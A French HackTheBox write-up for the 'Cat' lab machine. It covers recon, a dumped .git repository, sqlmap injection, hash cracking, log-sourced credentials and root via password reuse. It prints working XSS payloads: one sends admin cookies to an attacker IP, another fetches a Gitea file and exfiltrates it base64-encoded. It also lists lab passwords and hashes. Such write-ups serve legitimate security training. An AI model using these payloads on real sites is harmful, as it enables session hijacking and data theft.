---
description: >-
  Cat HackTheBox Medium Linux machine writeup covering Directory Fuzzing (.git file), Source Code Analysis (Git Repository Dump), Stored XSS exploitation & Session Hijacking, and SQL Injection (SQLite) using sqlmap, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cat HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/646" %}

{% hint style="warning" %}
**Skills:**

* Directory Fuzzing (.git file)
* Source Code Analysis (Git Repository Dump)
* Stored XSS Exploitation & Session Hijacking
* SQL Injection (SQLite) using sqlmap
* Password Hash Cracking
* Port Forwarding via SSH
* Exploitation of Gitea (v1.22.0) – Stored XSS
* Sensitive Data Exfiltration via XSS Payloads
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{36A13240-08CF-49ED-8E15-5EDA5B72AE08}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{F8B5AC81-EDA3-4223-8B19-D22753B5B0A9}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.53 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{1057D700-0721-42D3-9735-B60ABF544C4A}.png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```purebasic
nmap -sCV -p22,80 10.10.11.53 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2931).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/{33B51646-9756-4102-AC27-56EC6F5E6CEF}.png" alt="" width="563"><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/{43D645F4-4C24-4B58-A750-9EF530266ACF}.png" alt=""><figcaption></figcaption></figure>

En accédant au site `http://cat.htb`, on trouve un formulaire d’enregistrement.

<figure><img src="../../../.gitbook/assets/{DD4FF287-BBB5-4592-AB8D-592D7CB00AC1}.png" alt=""><figcaption></figcaption></figure>

On remarque également une fonctionnalité de vote.

<figure><img src="../../../.gitbook/assets/{9EF9FF4C-F1A5-4E3B-B50C-800F1A2A40B4}.png" alt=""><figcaption></figcaption></figure>

**Fuzzing des répertoires**

On lance `gobuster` pour découvrir des chemins cachés :

```bash
gobuster dir -u http://cat.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -x php
```

<figure><img src="../../../.gitbook/assets/{2D9B08C2-9EF3-4DA2-829D-FB1152F9DA81}.png" alt=""><figcaption></figcaption></figure>

Cela révèle plusieurs fichiers intéressants, notamment un répertoire `.git`.

<figure><img src="../../../.gitbook/assets/{333D743D-4D23-4D7C-9767-21B721325D82}.png" alt="" width="563"><figcaption></figcaption></figure>

**Dump du dépôt Git**

On utilise `git-dumper` pour récupérer le contenu du dépôt :

```bash
git-dumper http://cat.htb/.git git
```

<figure><img src="../../../.gitbook/assets/image (2932).png" alt=""><figcaption></figcaption></figure>

En inspectant le code source, on identifie une **vulnérabilité SQL** ainsi qu’une possibilité de **XSS stockée**.

<figure><img src="../../../.gitbook/assets/image (2933).png" alt=""><figcaption></figcaption></figure>

## Vulnerability XSS

L’application accepte les champs _nom d’utilisateur_ et _email_ sans filtrage approprié. Cela permet l’injection de scripts malveillants.

<figure><img src="../../../.gitbook/assets/{7E675F74-A87C-400F-8F48-032113ADFC7A}.png" alt=""><figcaption></figcaption></figure>

**Payload XSS**

On crée un utilisateur avec le nom suivant :

```javascript
<script>document.location='http://10.10.14.154:8081/?c='+document.cookie;</script>
```

**Réception du cookie admin**

On écoute sur le port 8081 :

```bash
python -m http.server 8081
```

<figure><img src="../../../.gitbook/assets/{D2B4E367-F711-49BC-8357-6FCD46C36B45}.png" alt=""><figcaption></figcaption></figure>

Une fois le cookie capturé, on obtient la session de l’administrateur :

<figure><img src="../../../.gitbook/assets/image (2934).png" alt=""><figcaption></figcaption></figure>

On modifie notre cookie de session pour celui de l’admin et accédons à la **console d'administration**.

<figure><img src="../../../.gitbook/assets/image (2935).png" alt=""><figcaption></figcaption></figure>

## Injection SQL (SQLite)

<figure><img src="../../../.gitbook/assets/image (2936).png" alt=""><figcaption></figcaption></figure>

Avec un accès admin, on lance `sqlmap` sur un formulaire vulnérable

{% code overflow="wrap" %}
```bash
sqlmap -u "http://cat.htb/accept_cat.php" --cookie="PHPSESSID=i4cao7dtdfk1bs713p57cfq719" --data="catId=1&catName=123" -p catName --level 3 --risk 3 --batch --random-agent --tables --dump --dbms=sqlite --threads 10
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2937).png" alt=""><figcaption></figcaption></figure>

**Récupération des hashes**

On obtient les **hashs des mots de passe** des utilisateurs. Voici quelques exemples :

```
d1bbba3670feb9435c9841e46e60ee2f
ac369922d560f17d6eeb8b2c7dec498c
42846631708f69c00ec0c0a8aa4a92ad
39e153e825c4a3d314a0dc7f7475ddbe
781593e060f8d065cd7281c5ec5b4b86
1b6dce240bbfbc0905a664ad199e18f8
c598f6b844a36fa7836fba0835f1f6
e41ccefa439fc454f7eadbf1f139ed8a
24a8ec003ac2e1b3c5953a6f95f8f565
88e4dceccd48820cf77b5cf6c08698ad
```

**Crack des mots de passe**

À l’aide de [CrackStation](https://crackstation.net), on réussit à identifier le mot de passe de l’utilisateur `rosa` :

{% embed url="https://crackstation.net/" %}

<figure><img src="../../../.gitbook/assets/{2D327CE5-420B-4484-8241-3F9A555AB405}.png" alt=""><figcaption></figcaption></figure>

* **username** : rosa
* **password** : soyunaprincesarosa

Connexion SSH avec les identifiants récupérés :

```bash
ssh rosa@cat.htb
```

<figure><img src="../../../.gitbook/assets/{B73874B2-6A4E-4FF6-8D7F-E79235F43528}.png" alt=""><figcaption></figcaption></figure>

### Pivoting User Axel

#### Enumeration LinPEAS:

```bash
./linpeas.sh
```

{% embed url="https://github.com/peass-ng/PEASS-ng/releases/tag/20250401-a1b119bc" %}

Rosa est dans le groupe `adm`, accès à:

```bash
cat /var/log/apache2/access.log | grep "axel"
```

<figure><img src="../../../.gitbook/assets/image (2938).png" alt=""><figcaption></figcaption></figure>

Identifiants trouvés :

* Username: axel
* Password : aNdZwgC4tI9gnVXv\_e3Q

<figure><img src="../../../.gitbook/assets/image (2939).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2940).png" alt="" width="563"><figcaption></figcaption></figure>

## Escalade de privilège

### Découverte de ports internes :

```bash
netstat -tuln
```

* **Node.js** (port 3000)
* **SMTP** (587, 25)

Services identifiés

<figure><img src="../../../.gitbook/assets/image (2945).png" alt=""><figcaption></figcaption></figure>

#### Redirection de ports

```bash
sudo ssh -L 3000:127.0.0.1:3000 -L 587:127.0.0.1:587 -L 25:127.0.0.1:25 axel@cat.htb
```

### Vulnerability XSS sur Gitea (v1.22.0)

Sur `http://localhost:3000` ➜ **Gitea** accessible.

<figure><img src="../../../.gitbook/assets/{1879616B-7399-4046-AD97-B5758EB0CB84}.png" alt=""><figcaption></figcaption></figure>

Connexion avec les identifiants d’Axel.

<figure><img src="../../../.gitbook/assets/image (2942).png" alt=""><figcaption></figcaption></figure>

Vulnerability XSS connue.

<figure><img src="../../../.gitbook/assets/image (2944).png" alt=""><figcaption></figcaption></figure>

On crée un projet avec une description contenant :

```bash
<a href=javascript:alert()>XSS test</a>
```

<figure><img src="../../../.gitbook/assets/image (2947).png" alt=""><figcaption></figcaption></figure>

* Résultat:

<figure><img src="../../../.gitbook/assets/image (2946).png" alt=""><figcaption></figcaption></figure>

### Mail intercepté via LinPEAS

<figure><img src="../../../.gitbook/assets/image (2948).png" alt=""><figcaption></figcaption></figure>

Contenu d’un email :

* jobert@localhost doit vérifier le dépôt Gitea

<figure><img src="../../../.gitbook/assets/image (2949).png" alt=""><figcaption></figcaption></figure>

On envoie un lien XSS contenant un script d’exfiltration qui lit le contenu de la page `index.php` du dépôt Gitea, l’encode en Base64, puis l’envoie vers notre serveur web

{% code overflow="wrap" %}
```bash
<a href="javascript:fetch('http://localhost:3000/administrator/Employee-management/raw/branch/main/index.php').then(response => response.text()).then(data => fetch('http://10.10.14.192:8080/?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));">PWNED</a>
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2952).png" alt=""><figcaption></figcaption></figure>

#### Via notre serveur web

```bash
python -m http.server 8080
```

<figure><img src="../../../.gitbook/assets/image (2953).png" alt=""><figcaption></figcaption></figure>

#### Contenu exfiltré (base64 décodé) :

```bash
echo "PD9waHAKJHZhbGlkX3VzZXJuYW1lID0gJ2FkbWluJzsKJHZhbGlkX3Bhc3N3b3JkID0gJ0lLdzc1ZVIwTVI3Q01JeGhIMCc7CgppZiAoIWlzc2V0KCRfU0VSVkVSWydQSFBfQVVUSF9VU0VSJ10pIHx8ICFpc3NldCgkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSkgfHwgCiAgICAkX1NFUlZFUlsnUEhQX0FVVEhfVVNFUiddICE9ICR2YWxpZF91c2VybmFtZSB8fCAkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSAhPSAkdmFsaWRfcGFzc3dvcmQpIHsKICAgIAogICAgaGVhZGVyKCdXV1ctQXV0aGVudGljYXRlOiBCYXNpYyByZWFsbT0iRW1wbG95ZWUgTWFuYWdlbWVudCInKTsKICAgIGhlYWRlcignSFRUUC8xLjAgNDAxIFVuYXV0aG9yaXplZCcpOwogICAgZXhpdDsKfQoKaGVhZGVyKCdMb2NhdGlvbjogZGFzaGJvYXJkLnBocCcpOwpleGl0Owo%2FPgoK" | base64 -d 
```

* $valid\_username = 'admin';
* $valid\_password = 'IKw75eR0MR7CMIxhH0';

<figure><img src="../../../.gitbook/assets/image (2954).png" alt=""><figcaption></figcaption></figure>

#### Escalade root

Il y a une réutilisation d'identifants pour l'user root

```bash
su root
```

<figure><img src="../../../.gitbook/assets/image (2955).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2956).png" alt="" width="487"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E04D0081-7244-49A2-9047-BB42B52969A2}.png" alt=""><figcaption></figcaption></figure>
